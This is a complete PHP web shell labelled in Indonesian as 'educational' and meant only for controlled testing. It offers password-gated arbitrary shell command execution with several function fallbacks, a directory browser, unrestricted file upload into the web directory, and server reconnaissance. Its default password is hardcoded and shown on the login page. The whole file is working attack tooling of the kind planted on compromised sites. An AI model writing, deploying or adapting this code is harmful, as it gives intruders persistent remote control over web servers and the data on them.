<?php
// ============================================
// WEBSHELL EDUKASI - UNTUK TUJUAN PEMBELAJARAN
// Hanya untuk testing di lingkungan terkontrol
// ============================================

session_start();

// Password default (ubah sesuai kebutuhan)
$default_password = 'password123';

// Fungsi untuk eksekusi command
function executeCommand($cmd)
{
    if (empty($cmd)) return "Perintah kosong";

    if (function_exists('system')) {
        ob_start();
        system($cmd);
        $output = ob_get_contents();
        ob_end_clean();
    } elseif (function_exists('shell_exec')) {
        $output = shell_exec($cmd);
    } elseif (function_exists('exec')) {
        exec($cmd, $output, $return_var);
        $output = implode("\n", $output);
    } elseif (function_exists('passthru')) {
        ob_start();
        passthru($cmd);
        $output = ob_get_contents();
        ob_end_clean();
    } else {
        $output = "Fungsi eksekusi command tidak tersedia";
    }

    return $output ?: "Command dieksekusi tanpa output";
}

// Fungsi untuk menampilkan file
function listFiles($dir = '.')
{
    $files = scandir($dir);
    $result = "<h4>Direktori: $dir</h4><ul>";
    foreach ($files as $file) {
        if ($file == '.' || $file == '..') continue;
        $path = $dir . '/' . $file;
        $type = is_dir($path) ? '[DIR]' : '[FILE]';
        $result .= "<li>$type <a href='?dir=" . urlencode($path) . "'>$file</a></li>";
    }
    $result .= "</ul>";
    return $result;
}

// Proses login
if (isset($_POST['login'])) {
    if ($_POST['password'] == $default_password) {
        $_SESSION['logged_in'] = true;
        $_SESSION['login_time'] = time();
    } else {
        $error = "Password salah!";
    }
}

// Logout
if (isset($_GET['logout'])) {
    session_destroy();
    header("Location: ?");
    exit;
}

// Cek session timeout (30 menit)
if (isset($_SESSION['login_time']) && (time() - $_SESSION['login_time'] > 1800)) {
    session_destroy();
    header("Location: ?");
    exit;
}

// Variabel untuk output
$output = "";
$current_dir = isset($_GET['dir']) ? $_GET['dir'] : '.';

// Eksekusi command jika sudah login
if (isset($_SESSION['logged_in']) && $_SESSION['logged_in'] === true) {
    // Eksekusi command
    if (isset($_POST['cmd'])) {
        $cmd = $_POST['cmd'];
        $output = "<div class='output'><strong>Command:</strong> " . htmlspecialchars($cmd) . "\n";
        $output .= "<strong>Output:</strong>\n<pre>" . htmlspecialchars(executeCommand($cmd)) . "</pre></div>";
    }

    // Upload file
    if (isset($_FILES['upload_file'])) {
        $target_file = basename($_FILES['upload_file']['name']);
        if (move_uploaded_file($_FILES['upload_file']['tmp_name'], $target_file)) {
            $output = "<div class='success'>File berhasil diupload: $target_file</div>";
        } else {
            $output = "<div class='error'>Gagal upload file</div>";
        }
    }
}
?>
<!DOCTYPE html>
<html>

<head>
    <title>Webshell Edukasi</title>
    <style>
        body {
            font-family: Arial, sans-serif;
            margin: 20px;
            background: #f4f4f4;
        }

        .container {
            max-width: 1200px;
            margin: auto;
            background: white;
            padding: 20px;
            border-radius: 5px;
        }

        .login-form {
            max-width: 300px;
            margin: 100px auto;
        }

        input,
        textarea,
        select {
            width: 100%;
            padding: 8px;
            margin: 5px 0;
        }

        button {
            background: #4CAF50;
            color: white;
            padding: 10px;
            border: none;
            cursor: pointer;
        }

        .output {
            background: #222;
            color: #0f0;
            padding: 10px;
            margin: 10px 0;
            border-radius: 3px;
        }

        .success {
            background: #d4edda;
            color: #155724;
            padding: 10px;
        }

        .error {
            background: #f8d7da;
            color: #721c24;
            padding: 10px;
        }

        .nav {
            background: #333;
            color: white;
            padding: 10px;
        }

        .file-list {
            border: 1px solid #ddd;
            padding: 10px;
            margin: 10px 0;
        }
    </style>
</head>

<body>
    <div class="container">
        <?php if (!isset($_SESSION['logged_in']) || $_SESSION['logged_in'] !== true): ?>
            <!-- Form Login -->
            <div class="login-form">
                <h2>Webshell Edukasi - Login</h2>
                <?php if (isset($error)) echo "<div class='error'>$error</div>"; ?>
                <form method="POST">
                    <input type="password" name="password" placeholder="Password" required>
                    <button type="submit" name="login">Login</button>
                </form>
                <p><small>Password default: <?php echo $default_password; ?></small></p>
                <p><small><strong>Peringatan:</strong> Hanya untuk testing di server sendiri!</small></p>
            </div>
        <?php else: ?>
            <!-- Interface Webshell -->
            <div class="nav">
                <strong>Webshell Edukasi</strong>
                <span style="float: right;">
                    Server: <?php echo $_SERVER['SERVER_SOFTWARE']; ?> |
                    PHP: <?php echo phpversion(); ?> |
                    <a href="?logout" style="color: white;">Logout</a>
                </span>
            </div>

            <!-- Command Execution -->
            <h3>Command Execution</h3>
            <form method="POST">
                <input type="text" name="cmd" placeholder="Masukkan command (contoh: ls, pwd, whoami)" required>
                <button type="submit">Execute</button>
            </form>

            <!-- Predefined Commands -->
            <div style="margin: 10px 0;">
                <strong>Quick Commands:</strong>
                <?php
                $quick_commands = [
                    'pwd' => 'Show current directory',
                    'ls -la' => 'List files detailed',
                    'whoami' => 'Show current user',
                    'uname -a' => 'System info',
                    'df -h' => 'Disk usage'
                ];
                foreach ($quick_commands as $cmd => $desc): ?>
                    <a href="?quick=<?php echo urlencode($cmd); ?>" style="margin: 0 5px;"><?php echo $cmd; ?></a>
                <?php endforeach; ?>
            </div>

            <?php
            // Quick command dari link
            if (isset($_GET['quick'])) {
                $cmd = $_GET['quick'];
                $output = "<div class='output'><strong>Command:</strong> " . htmlspecialchars($cmd) . "\n";
                $output .= "<strong>Output:</strong>\n<pre>" . htmlspecialchars(executeCommand($cmd)) . "</pre></div>";
            }

            echo $output;
            ?>

            <!-- File Browser -->
            <h3>File Browser</h3>
            <div class="file-list">
                <?php echo listFiles($current_dir); ?>
            </div>

            <!-- File Upload -->
            <h3>File Upload</h3>
            <form method="POST" enctype="multipart/form-data">
                <input type="file" name="upload_file" required>
                <button type="submit">Upload</button>
            </form>

            <!-- PHP Info -->
            <h3>PHP Information</h3>
            <form method="POST">
                <input type="hidden" name="cmd" value="php -i">
                <button type="submit">Show PHP Info</button>
            </form>

            <!-- System Information -->
            <h3>System Information</h3>
            <div class="output">
                <pre><?php
                        echo "OS: " . php_uname() . "\n";
                        echo "User: " . get_current_user() . "\n";
                        echo "Memory Limit: " . ini_get('memory_limit') . "\n";
                        echo "Upload Max: " . ini_get('upload_max_filesize') . "\n";
                        echo "Disabled Functions: " . ini_get('disable_functions') . "\n";
                        ?></pre>
            </div>
        <?php endif; ?>
    </div>
</body>

</html>